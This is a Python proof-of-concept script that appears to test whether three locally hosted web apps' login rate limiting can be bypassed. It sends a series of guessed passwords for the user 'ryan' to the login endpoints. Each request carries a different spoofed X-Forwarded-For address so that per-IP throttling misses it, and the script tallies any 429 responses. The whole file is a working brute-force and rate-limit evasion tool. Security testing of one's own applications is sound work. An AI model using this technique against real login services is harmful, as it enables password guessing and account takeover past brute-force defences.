import requests
import time
import sys

# Demonstrates bypass of rate-limiting.
# Cycles IP of X-Forwarded-For in requests.
# 
# Usage:
#
# Run with `python3 rate-limiter-bypass.py <model>`,
# where model is `fable`, `sonnet`, or `opus`,
# e.g. `python3 rate-limiter-bypass sonnet`
#
# Use at least the following environment variables:
# On Fable:
#   TRUST_PROXY=1
# On Sonnet:
#   APP_URL=http://localhost
#   NODE_ENV=production
# On Opus:
#   TRUST_PROXY=1

debug = False # set `True` to see each request's response code
times = 35 # number of requests made

# --------------------------------------------------------------

usage = f"Usage:\n\tpython3 rate-limiter-bypass.py <model>\nwhere model is \"fable\", \"sonnet\", or \"opus\" depending on which webapp you are testing.\n"

if len(sys.argv) != 2:
    print(usage)
    sys.exit()
match sys.argv[1]:
    case "fable":
        path = "/api/login"
    case "sonnet":
        path = "/api/login"
    case "opus":
        path = "/api/auth/login"
    case _:
        print(usage)
        sys.exit()

baseUrl = "http://localhost:3000"
url = baseUrl + path
body = {
    "username": "ryan",
}
headers = { # taken from sample actual request
    "Host": "localhost:3000",
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:161.0) Gecko/20100101 Firefox/161.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Content-Type": "application/json",
    "Content-Length": "48",
    "Origin": baseUrl,
    "Sec-GPC": "1",
    "Connection": "keep-alive",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "Priority": "u=0",
    "X-FM-CSRF": "1" # CSRF token for Opus
}

basePassword = "ryan"

startTime = time.perf_counter()
codesFound = {
    429: 0
}

for i in range(0, times):
    # Guess ryan0, ryan1, ryan2, etc.
    body["password"] = basePassword + str(i)

    # Spoof original IP address
    headers["X-Forwarded-For"] = "198.51.100." + str(i)

    response = requests.post(url, json=body, headers=headers, timeout=10)
    if response.status_code in codesFound:
        codesFound[response.status_code] += 1
    else:
        codesFound[response.status_code] = 1

    if debug:
        print(f"status code: {response.status_code}\t(#{i+1})")

    if response.status_code == 429:
        print("--------------- Encountered a 429! ---------------")

endTime = time.perf_counter()
totalTime = endTime - startTime

print(f"Completed in {totalTime:.2f} seconds.")
for code,numFound in codesFound.items():
    print(f"Received {numFound} {code}s.")

